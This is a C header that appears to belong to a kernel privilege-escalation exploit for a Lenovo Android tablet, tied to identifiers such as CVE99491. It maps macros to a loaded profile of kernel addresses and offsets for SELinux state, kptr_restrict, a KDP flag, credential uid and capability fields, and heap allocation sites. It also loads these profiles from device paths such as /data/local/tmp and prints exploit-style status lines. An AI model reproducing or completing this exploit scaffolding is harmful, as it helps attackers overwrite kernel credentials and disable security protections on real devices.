#ifndef LENOVO_RUNTIME_H
#define LENOVO_RUNTIME_H
#include "lenovo_constants.h"
#include "lenovo_profile.h"

/* Map legacy macro names to the runtime-selected profile. */
#define SITE_SLIDE_INPUT   (g_prof.site_slide_input)
#define SITE_CRED          (g_prof.site_cred)
#define SITE_PARANOID      (g_prof.site_paranoid)
#define ADDR_SELINUX_STATE (g_prof.addr_selinux_state)
#define ADDR_KPTR_RESTRICT (g_prof.addr_kptr_restrict)
#define ADDR_KDP_ENABLE    (g_prof.addr_kdp_enable)
#define ADDR_CREDS_HASH    (g_prof.addr_creds_hash)
#define INPUT_DEV_REQ      (g_prof.input_dev_req)
#define INPUT_DEV_ALLOC    (g_prof.input_dev_alloc)
#define CRED_REQ           (g_prof.cred_req)
#define CRED_ALLOC         (g_prof.cred_alloc)
#define SIGNAL_STRUCT_SIZE (g_prof.signal_struct_size)
#define DEV_EVBIT          (g_prof.dev_evbit)
#define DEV_SWBIT          (g_prof.dev_swbit)
#define DEV_SWSTATE        (g_prof.dev_swstate)
#define DEV_NUM            (g_prof.dev_num)
#define DEV_MAX            (g_prof.dev_max)
#define DEV_VALS           (g_prof.dev_vals)
#define CRED_UID           (g_prof.cred_uid)
#define CRED_EUID          (g_prof.cred_euid)
#define CRED_FSUID         (g_prof.cred_fsuid)
#define CRED_CAP_INH       (g_prof.cred_cap_inh)
#define CRED_CAP_PRM       (g_prof.cred_cap_prm)
#define CRED_CAP_EFF       (g_prof.cred_cap_eff)
#define CRED_CAP_BSET      (g_prof.cred_cap_bset)
#define CRED_CAP_AMB       (g_prof.cred_cap_amb)

/*
 * Load the profile once per translation unit.  If CVE_PROFILE or
 * CVE99491_PROFILE is set, that file is the only candidate and a load
 * failure fails closed (no offsets).  Otherwise the staged profile file is
 * tried, then the compiled TB375FC defaults.
 */
static inline void lenovo_profile_init(void) {
    static int inited = 0;
    const char *explicit_path;
    const char *files[3];
    int loaded = 0;

    if (inited) return;
    inited = 1;
    lenovo_profile_set_defaults();
    explicit_path = getenv("CVE_PROFILE");
    if (!explicit_path || !*explicit_path)
        explicit_path = getenv("CVE99491_PROFILE");
    if (explicit_path && *explicit_path) {
        if (lenovo_profile_load(explicit_path) == 0) {
            printf("[*] profile loaded: %s\n", explicit_path);
            printf("[*] profile release: %s\n", g_prof.release);
        } else {
            memset(&g_prof, 0, sizeof(g_prof));
            printf("[!] profile failed to load: %s\n", explicit_path);
        }
        return;
    }
    files[0] = "/data/local/tmp/cve98260/profile_99491.txt";
    files[1] = "./profile_99491.txt";
    files[2] = NULL;
    for (int i = 0; files[i]; i++) {
        if (lenovo_profile_load(files[i]) == 0) {
            printf("[*] profile loaded: %s\n", files[i]);
            printf("[*] profile release: %s\n", g_prof.release);
            loaded = 1;
            break;
        }
    }
    if (!loaded) {
        printf("[*] profile: using compiled defaults (%s)\n", g_prof.release);
    }
}
#endif
